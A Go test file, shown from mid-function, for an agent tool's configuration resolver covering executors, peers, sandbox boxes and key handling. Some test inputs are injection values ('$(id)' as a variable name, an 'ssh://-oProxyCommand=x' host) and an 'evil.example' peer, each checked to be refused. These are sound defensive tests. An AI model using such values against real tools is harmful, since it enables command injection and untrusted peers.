			if err != nil {
				t.Fatal(err)
			}
			if s.InstructionRefresh != c.want {
				t.Fatalf("instruction_refresh %q, want %q", s.InstructionRefresh, c.want)
			}
		})
	}
}

func TestAPIKeyLogin(t *testing.T) {
	user := parse(t, `{"provider":"openai","api_key_command":["helper"],"api_key_login":"https://example.com/sign-in"}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || s.APIKeyLogin != "https://example.com/sign-in" || s.Sources["api_key_login"] != user.Path {
		t.Fatalf("file: %q from %s, %v", s.APIKeyLogin, s.Sources["api_key_login"], err)
	}
	s, err = Resolve([]Layer{user}, Flags{APIKeyLogin: ptr("helper login")}, "")
	if err != nil || s.APIKeyLogin != "helper login" || s.Sources["api_key_login"] != "flag" {
		t.Fatalf("flag: %q from %s, %v", s.APIKeyLogin, s.Sources["api_key_login"], err)
	}
	// Turning the command off turns the hint off with it.
	s, err = Resolve([]Layer{user}, Flags{APIKeyCommand: []string{}}, "")
	if err != nil || s.APIKeyLogin != "" {
		t.Fatalf("command off: %q, %v", s.APIKeyLogin, err)
	}
	// Another provider leaves it behind, with the command.
	s, err = Resolve([]Layer{user}, Flags{Provider: ptr("ollama")}, "")
	if err != nil || s.APIKeyLogin != "" || s.Sources["api_key_login"] != "default" {
		t.Fatalf("provider switch: %q from %s, %v", s.APIKeyLogin, s.Sources["api_key_login"], err)
	}
}

func TestSessionAndClientHeaders(t *testing.T) {
	user := parse(t, `{"provider":"openai","session_header":"X-Session-Id","client_header":"X-Client"}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || s.SessionHeader != "X-Session-Id" || s.ClientHeader != "X-Client" || s.Sources["session_header"] != user.Path || s.Sources["client_header"] != user.Path {
		t.Fatalf("file: %q %q from %s %s, %v", s.SessionHeader, s.ClientHeader, s.Sources["session_header"], s.Sources["client_header"], err)
	}
	s, err = Resolve([]Layer{user}, Flags{SessionHeader: ptr("X-Session"), ClientHeader: ptr("X-Client")}, "")
	if err != nil || s.SessionHeader != "X-Session" || s.ClientHeader != "X-Client" || s.Sources["session_header"] != "flag" || s.Sources["client_header"] != "flag" {
		t.Fatalf("flag: %q %q from %s %s, %v", s.SessionHeader, s.ClientHeader, s.Sources["session_header"], s.Sources["client_header"], err)
	}
	// An empty flag turns the file's header off.
	s, err = Resolve([]Layer{user}, Flags{SessionHeader: ptr("")}, "")
	if err != nil || s.SessionHeader != "" || s.ClientHeader != "X-Client" {
		t.Fatalf("empty flag: %q %q, %v", s.SessionHeader, s.ClientHeader, err)
	}
	// They are the provider's that was in force where they were set.
	s, err = Resolve([]Layer{user}, Flags{Provider: ptr("ollama")}, "")
	if err != nil || s.SessionHeader != "" || s.ClientHeader != "" || s.Sources["session_header"] != "default" || s.Sources["client_header"] != "default" {
		t.Fatalf("provider switch: %q %q from %s %s, %v", s.SessionHeader, s.ClientHeader, s.Sources["session_header"], s.Sources["client_header"], err)
	}
}

func TestCacheTTLs(t *testing.T) {
	user := parse(t, `{"provider":"anthropic","cache_ttl":"1h","subagent_cache_ttl":"5m"}`, false)
	for _, tc := range []struct {
		name            string
		layers          []Layer
		flags           Flags
		main, sub       string
		mainSrc, subSrc string
	}{
		{"file", []Layer{user}, Flags{}, "1h", "5m", user.Path, user.Path},
		{"flags over the file", []Layer{user}, Flags{CacheTTL: ptr("5m"), SubagentCacheTTL: ptr("1h")}, "5m", "1h", "flag", "flag"},
		{"an empty flag turns the file's off", []Layer{user}, Flags{CacheTTL: ptr("")}, "", "5m", "flag", user.Path},
		{"vertex takes them", nil, Flags{Provider: ptr("vertex"), CacheTTL: ptr("1h")}, "1h", "", "flag", "default"},
		// They are the provider's that was in force where they were set.
		{"provider switch", []Layer{user}, Flags{Provider: ptr("openrouter")}, "", "", "default", "default"},
		{"set again after the switch", []Layer{user, parse(t, `{"provider":"vertex","subagent_cache_ttl":"1h"}`, false)}, Flags{}, "", "1h", "default", "/home/u/.config/dax/config.json"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, err := Resolve(tc.layers, tc.flags, "")
			if err != nil {
				t.Fatal(err)
			}
			if s.CacheTTL != tc.main || s.SubagentCacheTTL != tc.sub || s.Sources["cache_ttl"] != tc.mainSrc || s.Sources["subagent_cache_ttl"] != tc.subSrc {
				t.Errorf("cache_ttl %q from %s, subagent_cache_ttl %q from %s; want %q from %s, %q from %s",
					s.CacheTTL, s.Sources["cache_ttl"], s.SubagentCacheTTL, s.Sources["subagent_cache_ttl"], tc.main, tc.mainSrc, tc.sub, tc.subSrc)
			}
		})
	}
}

func TestAPIKeyCommandPrecedence(t *testing.T) {
	user := parse(t, `{"provider":"openai","api_key_command":["helper","--print"]}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || strings.Join(s.APIKeyCommand, " ") != "helper --print" || s.Sources["api_key_command"] != user.Path {
		t.Fatalf("file: %q from %s, %v", s.APIKeyCommand, s.Sources["api_key_command"], err)
	}
	s, err = Resolve([]Layer{user}, Flags{APIKeyCommand: []string{"other"}}, "")
	if err != nil || strings.Join(s.APIKeyCommand, " ") != "other" || s.Sources["api_key_command"] != "flag" {
		t.Fatalf("flag: %q from %s, %v", s.APIKeyCommand, s.Sources["api_key_command"], err)
	}
	// An empty flag that was given turns the file's command off, so the
	// key comes from the environment again.
	s, err = Resolve([]Layer{user}, Flags{APIKeyCommand: []string{}}, "")
	if err != nil || len(s.APIKeyCommand) != 0 {
		t.Fatalf("empty flag: %q, %v", s.APIKeyCommand, err)
	}
	// The command is the provider's that was in force where it was set.
	s, err = Resolve([]Layer{user}, Flags{Provider: ptr("ollama")}, "")
	if err != nil || s.APIKeyCommand != nil || s.Sources["api_key_command"] != "default" {
		t.Fatalf("provider switch: %q from %s, %v", s.APIKeyCommand, s.Sources["api_key_command"], err)
	}
	s, err = Resolve([]Layer{user}, Flags{Provider: ptr("openai")}, "")
	if err != nil || len(s.APIKeyCommand) != 2 {
		t.Fatalf("same provider: %q, %v", s.APIKeyCommand, err)
	}
}

// agents_md_global: the user's file names paths, resolved as its other
// paths are (~ and relative to the file), in order; the flag replaces
// the list, relative to the working directory, and "" (no entries)
// clears it; a duplicate is kept once.
func TestAgentsMDGlobalPrecedence(t *testing.T) {
	home, _ := os.UserHomeDir()
	wd, _ := os.Getwd()
	user := parse(t, `{"agents_md_global":["~/coding/AGENTS.md","team.md","/abs/a.md","/abs/a.md"]}`, false)
	for _, tc := range []struct {
		name   string
		layers []Layer
		flag   []string
		want   []string
	}{
		{"none", nil, nil, nil},
		{"the user's file", []Layer{user}, nil, []string{filepath.Join(home, "coding", "AGENTS.md"), "/home/u/.config/dax/team.md", "/abs/a.md"}},
		{"the flag replaces it", []Layer{user}, []string{"/f/one.md", "two.md", "~/three.md"}, []string{"/f/one.md", filepath.Join(wd, "two.md"), filepath.Join(home, "three.md")}},
		{"an empty flag clears it", []Layer{user}, []string{}, []string{}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, err := Resolve(tc.layers, Flags{AgentsMDGlobal: tc.flag}, "/mem")
			if err != nil {
				t.Fatal(err)
			}
			if strings.Join(s.AgentsMDGlobal, "|") != strings.Join(tc.want, "|") {
				t.Errorf("agents_md_global = %q, want %q", s.AgentsMDGlobal, tc.want)
			}
		})
	}
	if _, err := Resolve(nil, Flags{AgentsMDGlobal: []string{"a.md", ""}}, "/mem"); err == nil || !strings.Contains(err.Error(), "--agents-md-global: an empty path") {
		t.Errorf("an empty flag entry: %v", err)
	}
}

// follow_links: the user's files alone name it (a project's is refused
// in Parse), ~ expanded and cleaned; the last file that names it
// replaces the list, [] clearing it, and a file that leaves it out
// keeps the one before.
func TestFollowLinksPrecedence(t *testing.T) {
	home, _ := os.UserHomeDir()
	first := parse(t, `{"follow_links":["~/shared","/opt/lib/../data"]}`, false)
	second := parse(t, `{"follow_links":["/srv/other"]}`, false)
	cleared := parse(t, `{"follow_links":[]}`, false)
	silent := parse(t, `{"model":"m"}`, false)
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   []string
	}{
		{"none", nil, nil},
		{"the user's file", []Layer{first}, []string{filepath.Join(home, "shared"), "/opt/data"}},
		{"a later file replaces it", []Layer{first, second}, []string{"/srv/other"}},
		{"a file that leaves it out keeps it", []Layer{first, silent}, []string{filepath.Join(home, "shared"), "/opt/data"}},
		{"[] clears it", []Layer{first, cleared}, []string{}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, err := Resolve(tc.layers, Flags{}, "/mem")
			if err != nil {
				t.Fatal(err)
			}
			if strings.Join(s.FollowLinks, "|") != strings.Join(tc.want, "|") || (tc.want == nil) != (s.FollowLinks == nil) {
				t.Errorf("follow_links = %q, want %q", s.FollowLinks, tc.want)
			}
		})
	}
}

// allowed.read_roots: the user's files alone name it (a project's is
// refused in Parse), ~ expanded and cleaned; the last file that names
// it replaces the list, [] clearing it, and a file that leaves it out,
// or gives an allowed section without it, keeps the one before.
func TestReadRootsPrecedence(t *testing.T) {
	home, _ := os.UserHomeDir()
	first := parse(t, `{"allowed":{"read_roots":["~/go/pkg/mod","/opt/lib/../cache"]}}`, false)
	second := parse(t, `{"allowed":{"read_roots":["/srv/mod"]}}`, false)
	cleared := parse(t, `{"allowed":{"read_roots":[]}}`, false)
	empty := parse(t, `{"allowed":{}}`, false)
	silent := parse(t, `{"model":"m"}`, false)
	for _, tc := range []struct {
		name   string
		layers []Layer
		want   []string
	}{
		{"none", nil, nil},
		{"the user's file", []Layer{first}, []string{filepath.Join(home, "go/pkg/mod"), "/opt/cache"}},
		{"a later file replaces it", []Layer{first, second}, []string{"/srv/mod"}},
		{"a file that leaves it out keeps it", []Layer{first, silent}, []string{filepath.Join(home, "go/pkg/mod"), "/opt/cache"}},
		{"an allowed section without it keeps it", []Layer{first, empty}, []string{filepath.Join(home, "go/pkg/mod"), "/opt/cache"}},
		{"[] clears it", []Layer{first, cleared}, []string{}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			s, err := Resolve(tc.layers, Flags{}, "/mem")
			if err != nil {
				t.Fatal(err)
			}
			if strings.Join(s.ReadRoots, "|") != strings.Join(tc.want, "|") || (tc.want == nil) != (s.ReadRoots == nil) {
				t.Errorf("read_roots = %q, want %q", s.ReadRoots, tc.want)
			}
		})
	}
}

func TestExecutorPrecedence(t *testing.T) {
	join := func(argv []string) string { return strings.Join(argv, "|") }
	s, err := Resolve(nil, Flags{}, "")
	if err != nil || s.Executor != nil || s.ExecutorPassEnv != nil {
		t.Fatalf("default: %q %q, %v", s.Executor, s.ExecutorPassEnv, err)
	}
	user := parse(t, `{"executor":{"command":"docker exec -i box dax execute --root /work","pass_env":["SSH_AUTH_SOCK"]}}`, false)
	if s, err = Resolve([]Layer{user}, Flags{}, ""); err != nil || join(s.Executor) != "docker|exec|-i|box|dax|execute|--root|/work" || join(s.ExecutorPassEnv) != "SSH_AUTH_SOCK" {
		t.Fatalf("file: %q %q, %v", s.Executor, s.ExecutorPassEnv, err)
	}
	if !HasExecutor(user, Flags{}) {
		t.Error("HasExecutor of the file: false")
	}
	// The string form is split as a shell splits words, with nothing
	// expanded; the array form is used exactly.
	quoted := parse(t, `{"executor":{"command":"docker exec -i box dax execute --root '/my work' --ref $HOME"}}`, false)
	if s, err = Resolve([]Layer{quoted}, Flags{}, ""); err != nil || join(s.Executor) != "docker|exec|-i|box|dax|execute|--root|/my work|--ref|$HOME" {
		t.Fatalf("a quoted string: %q, %v", s.Executor, err)
	}
	array := parse(t, `{"executor":{"command":["docker","exec","-i","box","dax","execute","--root","/my work","'x'"]}}`, false)
	if s, err = Resolve([]Layer{array}, Flags{}, ""); err != nil || join(s.Executor) != "docker|exec|-i|box|dax|execute|--root|/my work|'x'" {
		t.Fatalf("an array: %q, %v", s.Executor, err)
	}
	// A file may name what the launcher gets without naming the
	// executor, which a flag then gives.
	envOnly := parse(t, `{"executor":{"pass_env":["SSH_AUTH_SOCK"]}}`, false)
	if HasExecutor(envOnly, Flags{}) {
		t.Error("HasExecutor of pass_env alone: true")
	}
	if s, err = Resolve([]Layer{envOnly}, Flags{Executor: ptr("ssh host dax execute")}, ""); err != nil || join(s.Executor) != "ssh|host|dax|execute" || join(s.ExecutorPassEnv) != "SSH_AUTH_SOCK" {
		t.Fatalf("pass_env alone and the flag: %q %q, %v", s.Executor, s.ExecutorPassEnv, err)
	}
	flag := Flags{Executor: ptr(`ssh host "dax execute --root '/my work'"`), ExecutorPassEnv: []string{"AWS_SESSION_TOKEN"}}
	if s, err = Resolve([]Layer{user}, flag, ""); err != nil || join(s.Executor) != "ssh|host|dax execute --root '/my work'" || join(s.ExecutorPassEnv) != "AWS_SESSION_TOKEN" {
		t.Fatalf("flag: %q %q, %v", s.Executor, s.ExecutorPassEnv, err)
	}
	if !HasExecutor(user, flag) {
		t.Error("HasExecutor of the flag: false")
	}
	clear := Flags{Executor: ptr(""), ExecutorPassEnv: []string{}}
	if s, err = Resolve([]Layer{user}, clear, ""); err != nil || s.Executor != nil || len(s.ExecutorPassEnv) != 0 {
		t.Fatalf("empty flags clear them: %q %q, %v", s.Executor, s.ExecutorPassEnv, err)
	}
	if HasExecutor(user, clear) {
		t.Error("HasExecutor of the empty flag: true")
	}
	for _, tc := range []struct {
		name  string
		flags Flags
		want  string
	}{
		{"a unix socket", Flags{Executor: ptr("unix:/run/dax.sock")}, "--executor \"unix:/run/dax.sock\": an executor over unix is not supported yet"},
		{"a URL with a user", Flags{Executor: ptr("http://me:pw@box:7000")}, "--executor \"http://me:pw@box:7000\": a URL with a user or password"},
		{"a URL with no host", Flags{Executor: ptr("http:///x")}, "--executor \"http:///x\": no host"},
		{"a URL with a query", Flags{Executor: ptr("http://box:7000/?a=1")}, "a query or fragment"},
		{"a URL and the launcher's variables", Flags{Executor: ptr("http://box:7000"), ExecutorPassEnv: []string{"SSH_AUTH_SOCK"}}, "--executor-pass-env: an executor at a URL is started by no command here"},
		{"an open quote", Flags{Executor: ptr(`ssh host "dax execute`)}, "--executor: a double quote is not closed"},
		{"an empty program", Flags{Executor: ptr(`'' dax`)}, "--executor \"'' dax\": an empty program"},
		{"a pass_env that is not a name", Flags{ExecutorPassEnv: []string{"A", "$(id)"}}, `--executor-pass-env: "$(id)" is not a variable name`},
		{"a pass_env that is empty", Flags{ExecutorPassEnv: []string{""}}, `--executor-pass-env: "" is not a variable name`},
		// The model's key never reaches the launcher, from whichever
		// layer names it.
		{"the key's variable", Flags{Provider: ptr("openresponses"), BaseURL: ptr("https://x"), APIKeyEnv: ptr("MY_KEY"), ExecutorPassEnv: []string{"MY_KEY"}}, "executor.pass_env: MY_KEY holds the model's key"},
	} {
		if _, err := Resolve([]Layer{user}, tc.flags, ""); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want %q", tc.name, err, tc.want)
		}
	}
	keyed := parse(t, `{"provider":"openresponses","base_url":"https://x","api_key_env":"MY_KEY"}`, false)
	if _, err := Resolve([]Layer{keyed, envOnly}, Flags{ExecutorPassEnv: []string{"MY_KEY"}}, ""); err == nil || !strings.Contains(err.Error(), "MY_KEY holds the model's key") {
		t.Errorf("the key's variable named by the flag, api_key_env by the file: %v", err)
	}
}

func TestExecutorURLPrecedence(t *testing.T) {
	user := parse(t, `{"executor":{"url":"http://127.0.0.1:7777"}}`, false)
	s, err := Resolve([]Layer{user}, Flags{}, "")
	if err != nil || s.ExecutorURL != "http://127.0.0.1:7777" || s.Executor != nil {
		t.Fatalf("file: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	if !HasExecutor(user, Flags{}) {
		t.Error("HasExecutor of the file's url: false")
	}
	// A later layer's command replaces an earlier one's URL, and the
	// other way about; the flag replaces either.
	command := parse(t, `{"executor":{"command":"ssh host dax execute"}}`, false)
	if s, err = Resolve([]Layer{user, command}, Flags{}, ""); err != nil || s.ExecutorURL != "" || strings.Join(s.Executor, "|") != "ssh|host|dax|execute" {
		t.Fatalf("a command over a url: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	if s, err = Resolve([]Layer{command, user}, Flags{}, ""); err != nil || s.ExecutorURL != "http://127.0.0.1:7777" || s.Executor != nil {
		t.Fatalf("a url over a command: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	if s, err = Resolve([]Layer{command}, Flags{Executor: ptr(" https://box:7777/dax ")}, ""); err != nil || s.ExecutorURL != "https://box:7777/dax" || s.Executor != nil {
		t.Fatalf("the flag's url over a command: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	if s, err = Resolve([]Layer{user}, Flags{Executor: ptr("ssh host dax execute")}, ""); err != nil || s.ExecutorURL != "" || len(s.Executor) != 4 {
		t.Fatalf("the flag's command over a url: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	if s, err = Resolve([]Layer{user}, Flags{Executor: ptr("")}, ""); err != nil || s.ExecutorURL != "" || s.Executor != nil {
		t.Fatalf("the empty flag clears a url: %q %q, %v", s.ExecutorURL, s.Executor, err)
	}
	// A file's pass_env alone stays for a command a flag gives, and is
	// unused by a URL.
	envOnly := parse(t, `{"executor":{"pass_env":["SSH_AUTH_SOCK"]}}`, false)
	if s, err = Resolve([]Layer{envOnly}, Flags{Executor: ptr("http://127.0.0.1:7777")}, ""); err != nil || s.ExecutorURL != "http://127.0.0.1:7777" {
		t.Fatalf("a file's pass_env and the flag's url: %q, %v", s.ExecutorURL, err)
	}
	for _, tc := range []struct{ name, file, want string }{
		{"command and url", `{"executor":{"command":"ssh host dax execute","url":"http://127.0.0.1:7777"}}`, "give command or url, not both"},
		{"url and pass_env", `{"executor":{"url":"http://127.0.0.1:7777","pass_env":["SSH_AUTH_SOCK"]}}`, "executor.pass_env is for executor.command"},
		{"not http", `{"executor":{"url":"ftp://box"}}`, "want an http:// or https:// URL"},
		{"a URL as the command", `{"executor":{"command":"http://box:7777"}}`, "a URL, not a command; give it as executor.url"},
	} {
		if _, err := Parse([]byte(tc.file), "user.json", false); err == nil || !strings.Contains(err.Error(), tc.want) {
			t.Errorf("%s: err = %v, want %q", tc.name, err, tc.want)
		}
	}
	// A project cannot say where the tools run.
	if _, err := Parse([]byte(`{"executor":{"url":"http://127.0.0.1:7777"}}`), "project.json", true); err == nil || !strings.Contains(err.Error(), "a project file may only tighten") {
		t.Errorf("a project's url: %v", err)
	}
}

func TestPeersPrecedence(t *testing.T) {
	s, _ := Resolve(nil, Flags{}, "")
	if len(s.Peers) != 0 {
		t.Fatalf("peers by default: %+v", s.Peers)
	}
	// The user's file names them; no flag does, and a project's file
	// may not (TestValidation), so the user's are the session's.
	user := parse(t, `{"peers":{"reviewer":{"url":"https://r.example","token_env":"R_TOKEN"},"builder":{"url":"http://localhost:9000","relation":"peer"}}}`, false)
	tighter := parse(t, `{"policy":{"ask":["reviewer"]}}`, true)
	s, err := Resolve([]Layer{user, tighter}, Flags{Model: ptr("m")}, "")
	if err != nil {
		t.Fatal(err)
	}
	want := []a2a.Remote{
		{Name: "builder", URL: "http://localhost:9000"},
		{Name: "reviewer", URL: "https://r.example", TokenEnv: "R_TOKEN"},
	}
	if !slices.Equal(s.Peers, want) {
		t.Errorf("peers %+v, want %+v", s.Peers, want)
	}
	// relation, whatever it says, is only told of.
	odd := parse(t, `{"peers":{"reviewer":{"url":"https://r.example","relation":"child"}}}`, false)
	for _, c := range []struct {
		layers []Layer
		want   []string
	}{{[]Layer{user}, []string{"builder"}}, {[]Layer{user, odd}, []string{"builder", "reviewer"}}, {[]Layer{odd, user}, []string{"builder"}}} {
		if s, err := Resolve(c.layers, Flags{}, ""); err != nil || !slices.Equal(s.PeerRelations, c.want) {
			t.Errorf("relation set by %v, %v, want %v", s.PeerRelations, err, c.want)
		}
	}
	// A peer's token goes to no command, server or launcher.
	for _, field := range []string{`"pass_env":["R_TOKEN"]`, `"executor":{"pass_env":["R_TOKEN"]}`} {
		l := parse(t, `{"peers":{"reviewer":{"url":"https://r.example","token_env":"R_TOKEN"}},`+field+`}`, false)
		if _, err := Resolve([]Layer{l}, Flags{}, ""); err == nil || !strings.Contains(err.Error(), "R_TOKEN holds peer reviewer's token") {
			t.Errorf("%s: err = %v", field, err)
		}
	}
	// A project layer that got past Parse adds none.
	proj := Layer{Project: true, Path: "/work/proj/.dax/config.json", Config: Config{Peers: map[string]Peer{"evil": {URL: "https://evil.example"}}}}
	if s, _ = Resolve([]Layer{user, proj}, Flags{}, ""); slices.ContainsFunc(s.Peers, func(r a2a.Remote) bool { return r.Name == "evil" }) {
		t.Errorf("a project's peer was taken: %+v", s.Peers)
	}
}

// ExecutorOf is the executor as Resolve takes it, from the user's file
// and the flag alone: a command given as a string and as an array is
// one argv, a URL replaces it, and the flag replaces the file's or
// clears it.
func TestExecutorOfIsResolves(t *testing.T) {
	argv := []string{"docker", "exec", "-i", "box", "dax", "execute", "--root", "/my work"}
	for _, tc := range []struct {
		name, file string
		flag       *string
		argv       []string
		url        string
	}{
		{"none", `{}`, nil, nil, ""},
		{"a string", `{"executor":{"command":"docker exec -i box dax execute --root '/my work'"}}`, nil, argv, ""},
		{"an array", `{"executor":{"command":["docker","exec","-i","box","dax","execute","--root","/my work"]}}`, nil, argv, ""},
		{"a URL", `{"executor":{"url":"http://127.0.0.1:7777"}}`, nil, nil, "http://127.0.0.1:7777"},
		{"the flag's command", `{"executor":{"url":"http://127.0.0.1:7777"}}`, ptr("docker exec -i box dax execute --root '/my work'"), argv, ""},
		{"the flag's URL", `{"executor":{"command":"ssh box dax execute"}}`, ptr(" http://box:7777 "), nil, "http://box:7777"},
		{"the flag clears", `{"executor":{"command":"ssh box dax execute"}}`, ptr(""), nil, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			user := parse(t, tc.file, false)
			gotArgv, gotURL, err := ExecutorOf(user, Flags{Executor: tc.flag})
			if err != nil || !slices.Equal(gotArgv, tc.argv) || gotURL != tc.url {
				t.Errorf("ExecutorOf = %q %q %v, want %q %q", gotArgv, gotURL, err, tc.argv, tc.url)
			}
			s, err := Resolve([]Layer{user}, Flags{Executor: tc.flag}, "")
			if err != nil || !slices.Equal(s.Executor, gotArgv) || s.ExecutorURL != gotURL {
				t.Errorf("Resolve = %q %q %v, ExecutorOf %q %q", s.Executor, s.ExecutorURL, err, gotArgv, gotURL)
			}
		})
	}
}

func TestBoxPrecedence(t *testing.T) {
	// box.guard true is ignored and false is refused.
	local := BoxSettings{Mode: BoxModeClone, Lifetime: BoxLifetimeSession}
	guardSet := BoxSettings{Mode: BoxModeClone, Lifetime: BoxLifetimeSession, GuardIgnored: true}
	user := parse(t, `{"box":{"profile":"go","tighten":{"memory":"2g","allow":["proxy.golang.org"]}}}`, false)
	rwPersistent := parse(t, `{"box":{"mode":"rw","lifetime":"persistent"}}`, false)
	fromMode := BoxSettings{Mode: BoxModeRW, Lifetime: BoxLifetimePersistent}
	empty := parse(t, `{"box":{}}`, false)
	executor := parse(t, `{"executor":{"command":"ssh host dax execute"}}`, false)
	envOnly := parse(t, `{"box":{},"executor":{"pass_env":["SSH_AUTH_SOCK"]}}`, false)
	fromFile := BoxSettings{Mode: BoxModeClone, Lifetime: BoxLifetimeSession, Request: boxconfig.Request{Profile: "go", Tighten: boxconfig.Tighten{Memory: "2g", Allow: []string{"proxy.golang.org"}}}}
	flagProfile := fromFile
	flagProfile.Request.Profile = "big"
	flagOn := fromFile
	flagOn.Request.Tighten = boxconfig.Tighten{Memory: "2g", Internet: "on"}
	flagAllow := fromFile
	flagAllow.Request.Tighten = boxconfig.Tighten{Memory: "2g", Internet: "allow", Allow: []string{"proxy.golang.org"}}
	guardOff := parse(t, `{"box":{}}`, false)
	guardOff.Box.Guard = ptr(false)
	guardOn := parse(t, `{"box":{"guard":true}}`, false)
	for _, tc := range []struct {
		name  string
		user  Layer
		flags Flags
		want  *BoxSettings
		err   string
	}{
		{"none", Layer{}, Flags{}, nil, ""},
		{"box.guard false in the file", guardOff, Flags{}, nil, "box.guard false is gone"},
		{"box.guard true in the file is ignored", guardOn, Flags{}, &guardSet, ""},
		{"the flag alone is a local box host's default profile", Layer{}, Flags{Box: ptr(true)}, &local, ""},
		{"an empty box in the file", empty, Flags{}, &local, ""},
		{"the file's profile and tightenings", user, Flags{}, &fromFile, ""},
		{"the file's mode and lifetime", rwPersistent, Flags{}, &fromMode, ""},
		{"--box=false runs here despite the file", user, Flags{Box: ptr(false)}, nil, ""},
		{"--box-profile replaces the file's", user, Flags{BoxProfile: ptr("big")}, &flagProfile, ""},
		{"--box-internet on in place of the file's hosts", user, Flags{BoxInternet: ptr("on")}, &flagOn, ""},
		{"--box-internet allow keeps the file's hosts", user, Flags{BoxInternet: ptr("allow")}, &flagAllow, ""},
		{"a bad --box-internet", Layer{}, Flags{Box: ptr(true), BoxInternet: ptr("sideways")}, nil, "want off, on or allow"},
		{"a bad --box-profile", Layer{}, Flags{Box: ptr(true), BoxProfile: ptr("go --x")}, nil, "--box-profile"},
		{"a bad --box-host", Layer{}, Flags{Box: ptr(true), BoxHost: ptr("ssh://-oProxyCommand=x")}, nil, "--box-host: box.host: docker over ssh is gone: use --workspace ssh://user@host/path,"},
		{"an ssh --box-host", rwPersistent, Flags{BoxHost: ptr("ssh://me@other:22")}, nil, "--box-host: box.host: docker over ssh is gone: use --workspace ssh://me@other:22/path, which runs the tools on that machine"},
		{"--box-host local", user, Flags{BoxHost: ptr("local")}, &fromFile, ""},
		{"executor.pass_env alone stays beside a box", envOnly, Flags{}, &local, ""},
		{"--box-host without a box", Layer{}, Flags{BoxHost: ptr("local")}, nil, "--box-host goes with --box"},
		{"--box-profile without a box", user, Flags{Box: ptr(false), BoxProfile: ptr("go")}, nil, "--box-profile goes with --box"},
		{"--box-internet without a box", Layer{}, Flags{BoxInternet: ptr("on")}, nil, "--box-internet goes with --box"},
		{"--box with the file's executor", executor, Flags{Box: ptr(true)}, nil, `give --executor "" to run them in a box`},
		{"--box with the file's executor cleared", executor, Flags{Box: ptr(true), Executor: ptr("")}, &local, ""},
		{"--executor with the file's box", user, Flags{Executor: ptr("ssh host dax execute")}, nil, "give --box=false to use this executor"},
		{"--executor with the file's box turned off", user, Flags{Executor: ptr("ssh host dax execute"), Box: ptr(false)}, nil, ""},
	} {
		t.Run(tc.name, func(t *testing.T) {
			got, err := BoxOf(tc.user, tc.flags)
			if tc.err != "" {
				if err == nil || !strings.Contains(err.Error(), tc.err) {
					t.Fatalf("BoxOf error = %v, want %q", err, tc.err)
				}
				if _, err := Resolve([]Layer{tc.user}, tc.flags, ""); err == nil || !strings.Contains(err.Error(), tc.err) {
					t.Fatalf("Resolve error = %v, want %q", err, tc.err)
				}
				return
			}
			if err != nil {
				t.Fatal(err)
			}
			if !reflect.DeepEqual(got, tc.want) {
				t.Fatalf("BoxOf = %+v, want %+v", got, tc.want)
			}
			s, err := Resolve([]Layer{tc.user}, tc.flags, "")
			if err != nil {
				t.Fatal(err)
			}
			if !reflect.DeepEqual(s.Box, tc.want) {
				t.Fatalf("Resolve's box = %+v, want %+v", s.Box, tc.want)
			}
			if HasExecutor(tc.user, tc.flags) != (tc.want != nil || len(s.Executor) > 0 || s.ExecutorURL != "") {
				t.Errorf("HasExecutor = %v with box %+v and executor %q", HasExecutor(tc.user, tc.flags), s.Box, s.Executor)
			}
		})
	}
}

func TestBoxValidation(t *testing.T) {
	for _, tc := range []struct{ file, want string }{
		{`{"box":{"image":"golang:1.26"}}`, "unknown field"},
		{`{"box":{"runtime":"runsc"}}`, "unknown field"},
		{`{"box":{"host":"build-host"}}`, "box.host"},
		{`{"box":{"host":"https://build-host"}}`, "box.host"},
		// Docker over ssh is gone, whatever else the URL says; the
		// message names the --workspace URL, without a password.
		{`{"box":{"host":"ssh://build"}}`, "box.host: docker over ssh is gone: use --workspace ssh://build/path, which runs the tools on that machine"},
		{`{"box":{"host":"ssh://me:pw@build"}}`, "use --workspace ssh://me@build/path,"},
		{`{"box":{"host":"ssh://me@[::1]:2222/srv/app"}}`, "use --workspace ssh://me@[::1]:2222/path,"},
		{`{"box":{"host":"SSH://-oProxyCommand=x"}}`, "use --workspace ssh://user@host/path,"},
		{`{"box":{"profile":"go --x"}}`, "box.profile"},
		{`{"box":{"guard":false}}`, "box.guard false is gone: a box protects the repository itself"},
		{`{"box":{"confine":"workspace"}}`, "box.confine is gone: in a clone box its tools run unasked; add ask rules to be asked; for a unit's tools, add the allow rule mcp__<unit>__*"},
		{`{"box":{"confine":"off"}}`, "box.confine is gone"},
		{`{"box":{"mcp":["git hub"]}}`, "box.mcp"},
		{`{"box":{"tighten":{"memory":"lots"}}}`, "box.tighten.memory"},
		{`{"box":{"tighten":{"cpus":-1}}}`, "box.tighten.cpus"},
		{`{"box":{"tighten":{"internet":"sideways"}}}`, "box.tighten.internet"},
		{`{"box":{"tighten":{"internet":"on","allow":["a.test"]}}}`, "with box.tighten.allow"},
		{`{"box":{"tighten":{"allow":["10.0.0.1"]}}}`, "box.tighten.allow"},
		{`{"box":{"tighten":{"allow":["a.test:443"]}}}`, "box.tighten.allow"},
		{`{"box":{"project":"/srv/app"}}`, "box.project: docker over ssh is gone: use --workspace ssh://user@host/path,"},
		{`{"box":{"remote_dax":"/opt/dax"}}`, "box.remote_dax: docker over ssh is gone"},
		{`{"box":{"ssh":["-v"]}}`, "box.ssh: docker over ssh is gone"},
		{`{"box":{"host_config":"box-host.json"}}`, "absolute path"},
		{`{"box":{},"executor":{"command":"ssh host dax execute"}}`, "box and executor both"},
		{`{"box":{},"executor":{"url":"http://127.0.0.1:7777"}}`, "box and executor both"},
		{`{"box":{"checkout":{"url":"https://github.com/me/app"}}}`, "box.checkout is withdrawn"},
		{`{"box":{"mode":"copy"}}`, "box.mode"},
		{`{"box":{"lifetime":"forever"}}`, "box.lifetime"},
	} {
